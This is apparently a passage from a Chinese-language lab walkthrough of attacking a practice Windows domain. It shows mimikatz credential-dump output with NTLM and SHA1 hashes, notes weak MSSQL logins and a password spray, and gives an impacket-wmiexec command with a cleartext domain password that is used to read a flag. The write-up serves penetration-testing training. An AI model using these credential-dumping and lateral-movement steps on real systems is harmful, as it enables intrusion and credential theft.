	 * Password : 8e b9 5d c1 87 4f 57 2d d6 19 54 62 08 9f 8a 72 de 47 0a d9 f0 c5 4f 56 3f 4e 98 a1 67 7c cf 03 2d 2c 12 24 33 fa a7 95 17 21 13 48 fd 6c 31 e2 e0 fd ba eb 96 33 3a ab c9 73 0f b0 a1 96 96 ed 05 31 7b ba 02 97 6a e8 df f8 98 a0 dd 5d 8a 73 35 ea df 07 16 07 91 ce ff ca 0a 9f 16 8c 73 c6 bb 1a bf 81 9b ab 7e 3b ec 33 ec ab cf 2b 3f db e7 6f 62 02 ae 5c ec 9a 04 07 60 74 09 b3 c9 2f 02 d6 61 9e fb 4a ca ec 90 e5 4c 21 1a ca dd 7d db a5 4f e3 a4 ff fb 9a 54 6b a8 39 9b 46 f1 45 73 49 68 b7 84 85 b8 8b ed 56 4d 18 55 94 3c 4f be 77 a0 63 47 8f 0a 46 18 be 30 8f f1 7d d4 bd 8b 54 91 a8 23 c1 6e ba 11 ec f0 b5 f4 0a 30 2a 2c b3 47 5a 2c d6 ad 2a 47 b2 ce 59 72 c6 99 2c fa f7 af a8 2f fd 69 18 e9 2d 98 1e b6 49 8a 7b 
	ssp :	
	credman :	

Authentication Id : 0 ; 41945 (00000000:0000a3d9)
Session           : UndefinedLogonType from 0
User Name         : (null)
Domain            : (null)
Logon Server      : (null)
Logon Time        : 2026/9/27 14:52:00
SID               : 
	msv :	
	 [00000003] Primary
	 * Username : OA$
	 * Domain   : GOD
	 * NTLM     : 7c617ab0aa175985a87bdbefc54747f3
	 * SHA1     : eec80b2abf75216e3875af065f947c3445374836
	tspkg :	
	wdigest :	
	kerberos :	
	ssp :	
	credman :	

Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : OA$
Domain            : GOD
Logon Server      : (null)
Logon Time        : 2026/9/27 14:52:00
SID               : S-1-5-18
	msv :	
	tspkg :	
	wdigest :	
	 * Username : OA$
	 * Domain   : GOD
	 * Password : (null)
	kerberos :	
	 * Username : oa$
	 * Domain   : GOD.ORG
	 * Password : (null)
	ssp :	
	credman :	

mimikatz(commandline) # exit
Bye!

```

老问题了无法进行哈希传递攻击

# 第三台

我们前面还发现了31和32两台机器的mssql的弱口令

![image-20260927205731397](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260927205731397.png)

我们连接一下

![image-20260927205758603](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260927205758603.png)

# 第四台

同上进行mssql连接

![image-20260927212501596](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260927212501596.png)

拿到这两台机器的shell后进行个密码抓取即可

# 第五台

利用之前的信息进行密码喷洒

获取账号密码后使用wmiexec即可

```
┌──(root㉿kali)-[/home/kali/Desktop/vshell_4.9.3/v_linux_amd64]
└─# proxychains4 -q impacket-wmiexec god.org/dbadmin:'admin!@#45'@192.168.3.21 -codec gbk
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] SMBv2.1 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>dir
 驱动器 C 中的卷没有标签。
 卷的序列号是 109F-E998

 C:\ 的目录

2024/06/30  15:43    <DIR>          360Downloads
2018/12/23  09:28    <DIR>          ExchangeSetupLogs
2025/11/26  00:33                32 flag.txt
2018/12/22  16:54    <DIR>          inetpub
2024/06/11  21:17    <DIR>          phpStudy
2018/12/23  09:12    <DIR>          Program Files
2024/06/30  15:42    <DIR>          Program Files (x86)
2019/03/14  17:58    <DIR>          tools
2018/12/22  16:55    <DIR>          Users
2026/09/27  21:43    <DIR>          Windows
               1 个文件             32 字节
               9 个目录 25,171,251,200 可用字节

C:\>stying flag.txt
'stying' 不是内部或外部命令，也不是可运行的程序
或批处理文件。

C:\>type flag.txt
dfe698807482495c6f199a273738f102

```

![image-20260927214423100](%E5%B0%8F%E8%BF%AAVPC%E5%9B%9B/image-20260927214423100.png)
